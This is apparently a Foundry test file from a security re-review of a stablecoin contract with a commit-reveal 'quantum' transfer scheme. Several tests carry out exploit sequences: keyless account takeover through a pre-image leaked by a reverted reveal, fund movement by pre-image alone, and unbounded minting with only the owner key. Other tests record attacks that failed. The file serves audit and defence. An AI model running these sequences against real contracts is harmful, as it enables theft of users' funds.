// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

// Independent FORGE Phase 4 re-review, range e7efe52..b7fa815.
// Run: FOUNDRY_TEST=test-sol-review2 forge test
// test_FINDING_* assert the claimed property and are expected to FAIL against b7fa815.
// test_HELD_* are attacks that did not work.

import "forge-std/Test.sol";
import "../public/contracts/QuantumShieldedDollar.sol";
import "../public/contracts/TransparentUpgradeableProxy.sol";

contract QsdReview2Test is Test {
    QuantumShieldedDollar t;
    address owner = address(0xA11CE);
    address mm = address(0xB0B);
    address co = address(0xC0);
    address pauser = address(0xD0);
    address proxyAdmin = address(0xAD);
    address minter = address(0x111);
    address alice = address(0xA1);
    address bob = address(0xB1);
    address mallory = address(0xBAD); // no keys of anyone; just an EOA watching the mempool
    address relayer = address(0x2E1A);
    address recoverer = address(0x5AFE);

    bytes32 rootPre = keccak256("root-secret");
    bytes32 alicePre = keccak256("alice-one-time-1");
    bytes32 aliceCommit;
    bytes32 aliceNext = keccak256(abi.encodePacked(keccak256("alice-one-time-2")));
    bytes32 malloryPre = keccak256("mallory-secret");
    bytes32 malloryCommit;
    uint256 constant DELAY = 20;

    function setUp() public {
        aliceCommit = keccak256(abi.encodePacked(alicePre));
        malloryCommit = keccak256(abi.encodePacked(malloryPre));
        QuantumShieldedDollar logic = new QuantumShieldedDollar();
        bytes memory init = abi.encodeCall(QuantumShieldedDollar.initialize, ("Q", "QUSD", 6, owner, mm, co, pauser, keccak256(abi.encodePacked(rootPre))));
        t = QuantumShieldedDollar(address(new TransparentUpgradeableProxy(address(logic), proxyAdmin, init)));
        vm.prank(mm);
        t.configureMinter(minter, 1_000_000e6);
        vm.prank(minter);
        t.mint(alice, 1_000e6);
        vm.prank(alice);
        t.registerQuantumCommitment(aliceCommit);
    }

    function _commit(address from, address to, uint256 amount, bytes32 pre, bytes32 next, address sender) internal {
        bytes32 h = t.quantumTransferHash(from, to, amount, pre, next);
        vm.prank(sender);
        t.commitQuantumTransfer(h);
    }

    // R2-I-A. A reveal that reverts publishes the pre-image while the commitment stays live. The
    // amount==0 rotation path ignores pause, so ANY address (no ECDSA key needed) that saw the
    // reverted reveal commits a rotation to its own commitment and takes the account over.
    // Trigger here: an ordinary pause lands in the block before alice's reveal.
    function test_FINDING_R2A_pauseMidDelay_revertedRevealLeaksPreimage_keylessTakeover() public {
        _commit(alice, bob, 10e6, alicePre, aliceNext, relayer);
        vm.roll(block.number + DELAY);
        vm.prank(pauser);
        t.setPaused(true); // incident response, unrelated to alice
        vm.prank(relayer);
        vm.expectRevert(bytes("Pausable: paused"));
        t.executeQuantumTransfer(alice, bob, 10e6, alicePre, aliceNext); // calldata (alicePre) now public

        _commit(alice, address(0), 0, alicePre, malloryCommit, mallory);
        vm.roll(block.number + DELAY);
        vm.prank(mallory);
        t.executeQuantumTransfer(alice, address(0), 0, alicePre, malloryCommit); // succeeds while paused

        vm.prank(pauser);
        t.setPaused(false);
        _commit(alice, mallory, 1_000e6, malloryPre, keccak256("x"), mallory);
        vm.roll(block.number + DELAY);
        vm.prank(mallory);
        try t.executeQuantumTransfer(alice, mallory, 1_000e6, malloryPre, keccak256("x")) {} catch {}
        assertEq(t.balanceOf(mallory), 0, "keyless observer of a reverted reveal drained the protected account");
    }

    // R2-I-A (variant). Same leak when compliance blacklists the destination during the delay.
    function test_FINDING_R2A_destinationBlacklistedMidDelay_keylessTakeover() public {
        _commit(alice, bob, 10e6, alicePre, aliceNext, relayer);
        vm.prank(co);
        t.setBlacklist(bob, true); // bob sanctioned for unrelated reasons
        vm.roll(block.number + DELAY);
        vm.prank(relayer);
        vm.expectRevert(bytes("Compliance: blacklisted"));
        t.executeQuantumTransfer(alice, bob, 10e6, alicePre, aliceNext);

        _commit(alice, mallory, 1_000e6, alicePre, malloryCommit, mallory);
        vm.roll(block.number + DELAY);
        vm.prank(mallory);
        try t.executeQuantumTransfer(alice, mallory, 1_000e6, alicePre, malloryCommit) {} catch {}
        assertEq(t.balanceOf(mallory), 0, "keyless observer of a reverted reveal drained the protected account");
    }

    // R2-I-B. Public copy: "second factor on top of normal signatures". The account's ECDSA signature is
    // no longer required at all: whoever holds the current pre-image (e.g. a leaked backup) moves funds.
    function test_FINDING_R2B_preimageAloneMovesFunds_noSignatureFactor() public {
        _commit(alice, mallory, 1_000e6, alicePre, malloryCommit, mallory);
        vm.roll(block.number + DELAY);
        vm.prank(mallory);
        try t.executeQuantumTransfer(alice, mallory, 1_000e6, alicePre, malloryCommit) {} catch {}
        assertEq(t.balanceOf(mallory), 0, "pre-image alone, without alice's signature, moved her funds");
    }

    // R2-I-C. I-2 is not resolved: the owner key alone controls supply, because setMasterMinter is
    // instant and owner-only. Attacker with the owner key creates two fresh keys and mints 1e30.
    function test_FINDING_R2C_ownerKeyAloneMintsUnboundedViaFreshMasterMinter() public {
        address m2 = address(0xF1);
        address y = address(0xF2);
        vm.prank(owner);
        t.setMasterMinter(m2);
        vm.prank(m2);
        t.configureMinter(y, 1e30);
        vm.prank(y);
        t.mint(y, 1e30);
        assertEq(t.balanceOf(y), 0, "owner key alone minted 1e30 in three transactions");
    }

    // R2-M. "neither the owner nor the master minter can be a minter": an existing minter can be made
    // owner (via transferOwnership) or master minter (via setMasterMinter) and keeps minting.
    function test_FINDING_R2M_existingMinterBecomesOwnerAndKeepsMinting() public {
        vm.prank(owner);
        t.transferOwnership(minter);
        vm.prank(minter);
        t.acceptOwnership();
        assertEq(t.owner(), minter);
        assertFalse(t.isMinter(t.owner()), "owner is also an active minter");
    }

    function test_FINDING_R2M_existingMinterBecomesMasterMinter() public {
        vm.prank(owner);
        t.setMasterMinter(minter);
        assertFalse(t.isMinter(t.masterMinter()), "master minter is also an active minter");
    }

    // ---------------- held ----------------

    function test_HELD_tooEarlyRevealLeak_ownerStillWinsRace() public {
        _commit(alice, bob, 10e6, alicePre, aliceNext, relayer);
        vm.roll(block.number + DELAY - 1);
        vm.expectRevert(bytes("PQC: transfer commitment too recent"));
        t.executeQuantumTransfer(alice, bob, 10e6, alicePre, aliceNext); // leaks alicePre
        _commit(alice, mallory, 1_000e6, alicePre, malloryCommit, mallory);
        vm.roll(block.number + 1);
        vm.expectRevert(bytes("PQC: transfer commitment too recent"));
        t.executeQuantumTransfer(alice, mallory, 1_000e6, alicePre, malloryCommit);
        t.executeQuantumTransfer(alice, bob, 10e6, alicePre, aliceNext);
        vm.roll(block.number + DELAY);
        vm.expectRevert(bytes("PQC: Invalid quantum signature pre-image"));
        t.executeQuantumTransfer(alice, mallory, 1_000e6, alicePre, malloryCommit);
        assertEq(t.balanceOf(mallory), 0);
    }

    function test_HELD_relayerCannotAlterAnyParameter() public {
        _commit(alice, bob, 10e6, alicePre, aliceNext, relayer);
        vm.roll(block.number + DELAY);
        vm.startPrank(relayer);
        vm.expectRevert(bytes("PQC: no matching transfer commitment"));
        t.executeQuantumTransfer(alice, relayer, 10e6, alicePre, aliceNext);
        vm.expectRevert(bytes("PQC: no matching transfer commitment"));
        t.executeQuantumTransfer(alice, bob, 11e6, alicePre, aliceNext);
        vm.expectRevert(bytes("PQC: no matching transfer commitment"));
        t.executeQuantumTransfer(alice, bob, 10e6, alicePre, malloryCommit);
        vm.expectRevert(bytes("PQC: no commitment registered")); // swapping `from` to an unprotected account
        t.executeQuantumTransfer(bob, bob, 10e6, alicePre, aliceNext);
        t.executeQuantumTransfer(alice, bob, 10e6, alicePre, aliceNext);
        vm.expectRevert(bytes("PQC: no matching transfer commitment")); // one-shot
        t.executeQuantumTransfer(alice, bob, 10e6, alicePre, aliceNext);
        vm.stopPrank();
    }

    function test_HELD_staleCommitAfterRotationIsDead() public {
        _commit(alice, bob, 10e6, alicePre, aliceNext, relayer);
        _commit(alice, mallory, 500e6, alicePre, malloryCommit, alice); // second commit, same pre-image
        vm.roll(block.number + DELAY);
        t.executeQuantumTransfer(alice, bob, 10e6, alicePre, aliceNext);
        vm.expectRevert(bytes("PQC: Invalid quantum signature pre-image"));
        t.executeQuantumTransfer(alice, mallory, 500e6, alicePre, malloryCommit);
    }

    function test_HELD_commitSquattingCannotBlockOrRedirect() public {
        bytes32 h = t.quantumTransferHash(alice, bob, 10e6, alicePre, aliceNext);
        vm.prank(mallory); // copies alice's commit from the mempool and lands first
        t.commitQuantumTransfer(h);
        vm.prank(alice);
        vm.expectRevert(bytes("PQC: commitment exists"));
        t.commitQuantumTransfer(h);
        vm.roll(block.number + DELAY);
        t.executeQuantumTransfer(alice, bob, 10e6, alicePre, aliceNext);
        assertEq(t.balanceOf(bob), 10e6);
    }

    function test_HELD_blacklistedSourceCannotRotateOrMove() public {
        _commit(alice, address(0), 0, alicePre, aliceNext, alice);
        vm.prank(co);
        t.setBlacklist(alice, true);
        vm.roll(block.number + DELAY);
        vm.expectRevert(bytes("Compliance: blacklisted"));
        t.executeQuantumTransfer(alice, address(0), 0, alicePre, aliceNext);
    }

    function test_HELD_overrideKillsOldEpochMintersAndOldMasterMinter() public {
        address m2 = address(0xF1);
        vm.prank(owner); // compromised owner installs its own master minter + minter
        t.setMasterMinter(m2);
        vm.prank(m2);
        t.configureMinter(mallory, 1e30);
        bytes32 newRoot = keccak256(abi.encodePacked(keccak256("root-2")));
        vm.prank(recoverer);
        t.commitEmergencyOverride(keccak256(abi.encode(rootPre, recoverer, newRoot, recoverer)));
        vm.roll(block.number + DELAY);
        vm.prank(recoverer);
        t.executeEmergencyOverride(rootPre, recoverer, newRoot);
        assertTrue(t.paused());
        vm.prank(recoverer);
        t.setPaused(false);
        vm.prank(mallory);
        vm.expectRevert(bytes("Not authorized minter"));
        t.mint(mallory, 1);
        vm.prank(minter); // pre-incident minter invalidated too
        vm.expectRevert(bytes("Not authorized minter"));
        t.mint(minter, 1);
        vm.prank(m2);
        vm.expectRevert(bytes("Unauthorized: not master minter"));
        t.configureMinter(mallory, 1);
        vm.prank(owner);
        vm.expectRevert(bytes("Unauthorized: not owner"));
        t.setMasterMinter(owner);
        // new owner cannot make itself master minter
        vm.prank(recoverer);
        vm.expectRevert(bytes("Master minter must differ from owner"));
        t.setMasterMinter(recoverer);
    }

    function test_HELD_ownerEqualsMasterMinterNotReachableByOrdering() public {
        address p = address(0xF3);
        vm.startPrank(owner);
        t.transferOwnership(p);
        t.setMasterMinter(p); // p is pending, not owner yet: allowed
        vm.stopPrank();
        vm.prank(p);
        vm.expectRevert(bytes("Owner must differ from master minter"));
        t.acceptOwnership();
        vm.prank(owner); // reverse order: master minter first, then offer it ownership
        t.setMasterMinter(address(0xF4));
        vm.prank(owner);
        t.transferOwnership(address(0xF4));
        vm.prank(address(0xF4));
        vm.expectRevert(bytes("Owner must differ from master minter"));
        t.acceptOwnership();
        vm.prank(owner);
        vm.expectRevert(bytes("Master minter must differ from owner"));
        t.setMasterMinter(owner);
        assertTrue(t.owner() != t.masterMinter());
    }
}
